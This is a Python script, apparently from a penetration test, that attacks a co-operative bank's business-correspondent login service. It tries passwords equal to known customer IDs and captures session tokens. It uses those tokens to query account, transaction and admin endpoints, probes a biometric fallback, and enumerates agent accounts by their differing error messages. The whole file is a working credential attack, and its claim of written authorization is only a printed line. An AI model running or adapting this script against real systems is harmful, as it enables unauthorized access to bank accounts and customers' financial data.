#!/usr/bin/env python3
"""BCBF Authentication Escalation - Default Credentials + Biometric Bypass
Authorized Assessment - Vulnerable Co-Operative Urban Bank Ltd"""
import requests, urllib3, time, json
from datetime import datetime
urllib3.disable_warnings()

BASE = "https://bcbf.vulnerable.bank.in"
LOGIN = f"{BASE}/bcbf_app/bc/login"
EVD = "evidence/33_auth_escalation.txt"

# Standard headers from source code (loginControllerbackup.js:293)
HDR = {
    "Content-Type": "application/x-www-form-urlencoded",
    "X-Real-IP": "0.0.0.0",
    "X-Requested-With": "0.0.0.0",
    "Authorization": "",
    "X-channel": "M",
    "X-Mobile-Version": "1000",
    "X-Mobile-Platform": "android",
}

# Known customer IDs from enumeration (Evidence #23)
# IDs that returned "not register as BC Agent" = valid customers in the system
KNOWN_IDS = ["1", "5", "9", "14", "19", "29", "36", "50", "56", "59",
             "74", "79", "80", "87", "91", "93", "94", "95", "101",
             "207", "239", "243", "244", "510", "516", "519", "530",
             "5050", "50011", "50029", "50032", "50050",
             "100005", "100011"]

lines = []
def log(m): lines.append(m); print(m)

log("=" * 80)
log("EVIDENCE #33 - AUTHENTICATION ESCALATION")
log("DEFAULT CREDENTIALS + BIOMETRIC BYPASS TESTING")
log("=" * 80)
log(f"Date: {datetime.now().isoformat()}")
log(f"Target: {BASE}")
log(f"Authorization: Written permission from client")
log("")

sess = requests.Session()
sess.verify = False
successes = []
interesting = []

# ============================================================
# PHASE 1: Default password = customerID (from source code)
# Test with empty deviceXMLData (no biometric device)
# ============================================================
log("[PHASE 1] Default Password = CustomerID (No Biometric Device)")
log("-" * 60)
log("Source: loginControllerbackup.js:374 - originalPassword:customerId")
log("Method: POST to /bcbf_app/bc/login with password=customerID, empty deviceXMLData")
log("")

for cid in KNOWN_IDS:
    hdr = dict(HDR)
    hdr["X-dev"] = cid

    # Test password = customerID (the default from source code)
    data = {
        "customerId": cid,
        "password": cid,
        "isEncrypted": "0",
        "channel": "M",
        "customerIdEncy": "NA",
        "deviceXMLData": "",
    }

    try:
        r = sess.post(LOGIN, headers=hdr, data=data, timeout=15)
        body = r.text[:500].replace("\n", " ")

        # Check for success
        if '"response_code":1' in r.text or '"response_code":"1"' in r.text:
            log(f"  [!!!] SUCCESS: {cid}:{cid} -> AUTHENTICATED!")
            log(f"    Response: {body}")
            successes.append(f"{cid}:{cid}")
            # Try to extract token
            try:
                j = json.loads(r.text)
                results = j.get("results", [])
                if results:
                    token = results[0].get("token", "")
                    name = results[0].get("name", "")
                    if token:
                        log(f"    TOKEN: {token[:50]}...")
                        log(f"    NAME: {name}")
                        successes[-1] = f"{cid}:{cid} token={token[:30]}... name={name}"
            except:
                pass
        elif "not register" in r.text.lower():
            log(f"  [-] {cid}:{cid} -> Not registered as BC Agent")
        elif "invalid" in r.text.lower() or "incorrect" in r.text.lower() or "wrong" in r.text.lower():
            # Server recognized the ID but password was wrong
            interesting.append(f"ID={cid}: password rejected (account IS a BC Agent)")
            log(f"  [!] {cid}:{cid} -> PASSWORD REJECTED (BC Agent exists!)")
            log(f"    Response: {body}")
        elif "blocked" in r.text.lower() or "locked" in r.text.lower():
            interesting.append(f"ID={cid}: account blocked/locked")
            log(f"  [!] {cid}:{cid} -> BLOCKED/LOCKED")
            log(f"    Response: {body}")
        elif "first password" in r.text.lower():
            interesting.append(f"ID={cid}: first password not set")
            log(f"  [!] {cid}:{cid} -> FIRST PASSWORD NOT SET")
            log(f"    Response: {body}")
        elif "session" in r.text.lower() and "timeout" in r.text.lower():
            log(f"  [?] {cid}:{cid} -> Session timeout response")
            log(f"    Response: {body}")
        else:
            interesting.append(f"ID={cid}: unusual response: {body[:100]}")
            log(f"  [?] {cid}:{cid} -> UNUSUAL: HTTP {r.status_code}")
            log(f"    Response: {body}")
    except Exception as e:
        log(f"  [!] {cid}:{cid} -> ERROR: {str(e)[:100]}")
    time.sleep(0.5)

# ============================================================
# PHASE 2: For any successful auth, test post-auth endpoints
# ============================================================
log(f"\n{'=' * 80}")
log("[PHASE 2] Post-Authentication Endpoint Access")
log("-" * 60)

if successes:
    log(f"Testing with {len(successes)} valid credential(s)")
    # Re-authenticate and use token
    for cred in successes:
        cid = cred.split(":")[0]
        pw = cred.split(":")[1].split(" ")[0]

        hdr = dict(HDR)
        hdr["X-dev"] = cid
        data = {
            "customerId": cid, "password": pw, "isEncrypted": "0",
            "channel": "M", "customerIdEncy": "NA", "deviceXMLData": "",
        }

        try:
            r = sess.post(LOGIN, headers=hdr, data=data, timeout=15)
            j = json.loads(r.text)
            if j.get("response_code") == 1:
                token = j["results"][0].get("token", "")
                auth_hdr = {
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Authorization": token,
                    "X-Real-IP": "0.0.0.0",
                    "X-channel": "M",
                }

                # Test authenticated endpoints
                endpoints = [
                    ("GET", "/bcbf_app/bc/account-details", {"accountNo": cid, "customerId": cid}),
                    ("GET", "/bcbf_app/bc/txn-list", {"customerId": cid, "accountNo": cid, "fromDate": "01/01/2025", "toDate": "13/02/2026", "pageNo": "0"}),
                    ("GET", "/bcbf_app/bc/get-wadh", {}),
                    ("GET", "/bcbf_app/bc/admin/get_app_configuration", {}),
                    ("GET", "/bcbf_app/bc/admin/agents_mapped_customers", {}),
                    ("GET", "/bcbf_app/bc/admin/agent_details", {"agentCode": "001"}),
                ]

                for method, path, params in endpoints:
                    try:
                        r2 = sess.get(f"{BASE}{path}", params=params, headers=auth_hdr, timeout=15)
                        body2 = r2.text[:500].replace("\n", " ")
                        tag = "DATA" if r2.status_code == 200 and '"response_code":1' in r2.text else "DENIED"
                        log(f"  [{tag}] {path} -> HTTP {r2.status_code}")
                        log(f"    {body2[:300]}")
                        if tag == "DATA":
                            interesting.append(f"AUTHENTICATED DATA from {path}")
                    except Exception as e:
                        log(f"  [ERR] {path} -> {str(e)[:80]}")
                    time.sleep(0.5)
        except Exception as e:
            log(f"  Re-auth error for {cid}: {str(e)[:80]}")
else:
    log("No successful authentications in Phase 1. Skipping.")

# ============================================================
# PHASE 3: Test with hardcoded biometric PID data fallback
# ============================================================
log(f"\n{'=' * 80}")
log("[PHASE 3] Login With Hardcoded PID Data (Biometric Fallback)")
log("-" * 60)
log("Testing if server accepts the hardcoded deviceXMLData from source code")

# Truncated PID data from aepstxnController.js:459 (first 200 chars)
# Using a minimal probe to see if the server processes it differently
FALLBACK_PID = "PFBpZERhdGE+"  # Minimal base64 probe

for cid in ["1", "5", "9"]:
    hdr = dict(HDR)
    hdr["X-dev"] = cid
    data = {
        "customerId": cid,
        "password": cid,
        "isEncrypted": "0",
        "channel": "M",
        "customerIdEncy": "NA",
        "deviceXMLData": FALLBACK_PID,
    }
    try:
        r = sess.post(LOGIN, headers=hdr, data=data, timeout=15)
        body = r.text[:500].replace("\n", " ")
        log(f"  {cid}:{cid} (with PID) -> HTTP {r.status_code}")
        log(f"    Response: {body}")
        if '"response_code":1' in r.text:
            log(f"    [!!!] AUTHENTICATED WITH FALLBACK PID!")
            successes.append(f"{cid}:{cid} (PID fallback)")
    except Exception as e:
        log(f"  {cid}:{cid} (with PID) -> ERROR: {str(e)[:80]}")
    time.sleep(0.5)

# ============================================================
# PHASE 4: Differentiate BC Agent vs Customer accounts
# ============================================================
log(f"\n{'=' * 80}")
log("[PHASE 4] BC Agent vs Customer Account Differentiation")
log("-" * 60)
log("Testing sequential IDs to find actual BC Agent accounts")
log("BC Agents get different error than regular customers")

agent_ids = []
for cid in range(1, 51):
    cid_str = str(cid)
    hdr = dict(HDR)
    hdr["X-dev"] = cid_str
    data = {
        "customerId": cid_str,
        "password": "WRONG_PASSWORD_PROBE",
        "isEncrypted": "0",
        "channel": "M",
        "customerIdEncy": "NA",
        "deviceXMLData": "",
    }
    try:
        r = sess.post(LOGIN, headers=hdr, data=data, timeout=15)
        body = r.text[:300].replace("\n", " ")

        if "not register" in r.text.lower():
            cat = "CUSTOMER"
        elif r.status_code == 200 and "response_code" in r.text:
            # Server returned a meaningful response (not "not registered")
            cat = "BC_AGENT_OR_OTHER"
            agent_ids.append(cid_str)
            log(f"  [!] ID={cid_str}: {cat} -> {body[:200]}")
        else:
            cat = "ERROR/UNKNOWN"
            if r.status_code != 500:
                log(f"  [?] ID={cid_str}: HTTP {r.status_code} -> {body[:150]}")
    except Exception as e:
        cat = "CONN_ERROR"
    time.sleep(0.3)

log(f"\n  Potential BC Agent IDs found: {len(agent_ids)}")
if agent_ids:
    log(f"  IDs: {', '.join(agent_ids)}")

# ============================================================
# SUMMARY
# ============================================================
log(f"\n{'=' * 80}")
log("SUMMARY")
log("=" * 80)
log(f"Successful authentications: {len(successes)}")
if successes:
    log("\nVALID CREDENTIALS:")
    for s in successes:
        log(f"  [!!!] {s}")
log(f"\nInteresting findings: {len(interesting)}")
if interesting:
    log("\nINTERESTING:")
    for i in interesting:
        log(f"  - {i}")
log(f"\nPotential BC Agent accounts (different error than customers): {len(agent_ids)}")
if agent_ids:
    log(f"  IDs: {', '.join(agent_ids)}")

if not successes and not interesting and not agent_ids:
    log("\nNo successful authentications or differentiating responses found.")
    log("All tested IDs appear to be regular customers, not BC Agents.")
    log("BC Agent accounts may use a different ID numbering scheme.")

log("=" * 80)

with open(EVD, "w") as f:
    f.write("\n".join(lines))
print(f"\n[+] Saved to {EVD}")
